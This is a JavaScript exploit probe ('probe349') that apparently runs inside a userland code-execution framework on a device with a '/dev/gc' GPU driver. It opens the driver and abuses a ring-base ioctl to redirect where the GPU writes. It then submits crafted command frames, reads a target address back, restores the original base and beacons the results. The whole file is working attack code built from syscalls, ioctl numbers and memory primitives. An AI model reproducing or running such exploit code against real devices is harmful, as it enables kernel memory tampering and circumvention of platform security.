// probe349 — TF-ring base/size ioctl 0x80048128 as a userland GPU-write lever.
// Points the TF ring base at ring+0x100000 (mapped, cold), then submits a frame
// (which may make the GPU deposit a timestamp/counter at the base), then reads
// the target back via TC/L2 and restores the original base (0xff0000000/0x20000).
// No PM4 memory write is involved; this is a driver ioctl path only.
const READ = 0x40108129, WRITE = 0x80048128, FRAME = 0xc0488131, CLOSE = 0xc0088133;
const TGT_LO = 0x00144000, TGT_HI = 0x000000f8; // 0xf800144000
const BASE = 0xf800144000n, SIZE = 0x4000;
const ORI = 0xff0000000n, ORIS = 0x20000;
let P = 0, W = 0, F = 0, C = 0, ro = 0, fd = -1;
let v1 = 0, v2 = 0, wr = -2, e = -9;
function zero(F) { for (let i = 0; i < 72; i++) write8(F + i, 0); }
function copyframe(lo, hi) {
  zero(F);
  write32(F + 0x04, 0x80000000);
  write32(F + 0x08, 0xc0044000);
  write32(F + 0x0c, 0x00000000);
  write32(F + 0x10, lo);
  write32(F + 0x14, 0x00000000);
  write32(F + 0x18, 0x0000226e);
  write32(F + 0x1c, 0x00000000);
  write32(F + 0x30, 0x80000000);
  write32(F + 0x34, 0x80000000);
  write32(F + 0x38, 0xc0011000);
  write32(F + 0x3c, 0x00000000);
}
function copyframeMem(lo, hi) {
  zero(F);
  write32(F + 0x04, 0x80000000);
  write32(F + 0x08, 0xc0044000);
  write32(F + 0x0c, 0x00100002); // TC/L2 source
  write32(F + 0x10, lo);
  write32(F + 0x14, hi);
  write32(F + 0x18, 0x0000226e);
  write32(F + 0x1c, 0x00000000);
  write32(F + 0x30, 0x80000000);
  write32(F + 0x34, 0x80000000);
  write32(F + 0x38, 0xc0011000);
  write32(F + 0x3c, 0x00000000);
}
function poc_prepare() {
  const s = '/dev/gc'; P = malloc(8);
  for (let i = 0; i < s.length; i++) write8(P + i, s.charCodeAt(i)); write8(P + s.length, 0);
  W = malloc(16); F = malloc(72); C = malloc(8); ro = malloc(16);
  for (let i = 0; i < 8; i++) write8(C + i, 0);
  globalThis.POC_ROUNDS = 7;
  globalThis.PROBE_OUTPUTS = [{ tag: 'r', addr: ro, length: 16 }];
}
function u64(a) { const b = native_context.stage.backing; return BigInt(stage_view.getUint32(a - b, true)) | (BigInt(stage_view.getUint32(a - b + 4, true)) << 32n); }
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  const FR = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, FRAME, F], tag: tag });
  const RD = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, READ, ro], tag: tag });
  const CL = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, CLOSE, C], tag: tag });
  if (R === 0) return [{ rax: 5, address: t.syscall_wrapper, args: [P, 2], tag: 'open' }, { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 1) {
    write64(W, BASE); write32(W + 8, SIZE); write32(W + 0xc, 0);
    return [{ rax: 54, address: t.syscall_wrapper, args: [fd, WRITE, W], tag: 'setBase' }, { address: t.errno_fn, args: [], tag: 'errno' }];
  }
  if (R === 2) return [RD('readBase'), { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 3) { copyframe(0x28eb, 0); return [FR('activity'), CL('close'), { address: t.errno_fn, args: [], tag: 'errno' }]; }
  if (R === 4) { copyframeMem(TGT_LO, TGT_HI); return [FR('tcTgt'), CL('closeT'), { address: t.errno_fn, args: [], tag: 'errno' }]; }
  if (R === 5) return [RD('readTgt'), { address: t.errno_fn, args: [], tag: 'errno' }];
  write64(W, ORI); write32(W + 8, ORIS); write32(W + 0xc, 0);
  return [{ rax: 54, address: t.syscall_wrapper, args: [fd, WRITE, W], tag: 'restore' }, { address: t.errno_fn, args: [], tag: 'errno' }];
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  if (R === 0) { fd = v[1] === null ? -1 : Number(BigInt.asIntN(64, v[1])); return false; }
  if (R === 1) { wr = v[1] === null ? -2 : Number(BigInt.asIntN(64, v[1])); return false; }
  if (R === 2) { v1 = Number((u64(ro) >> 8n) & 0xffffffffn); return false; }
  if (R === 3) return false;
  if (R === 4) return false;
  if (R === 5) { v2 = Number((u64(ro) >> 8n) & 0xffffffffn); return false; }
  try { e = read_uint32(read_memory(Number(BigInt.asIntN(64, v[v.length - 1])), 4, 'e'), 0); } catch (x) { e = -3; }
  return true;
}
function poc_finish() {
  const h = (x) => '0x' + (x >>> 0).toString(16);
  beacon('P349', `fd=${fd}|set=${wr}|base=${h(v1)}|tgt=${h(v2)}|e${e}`);
}
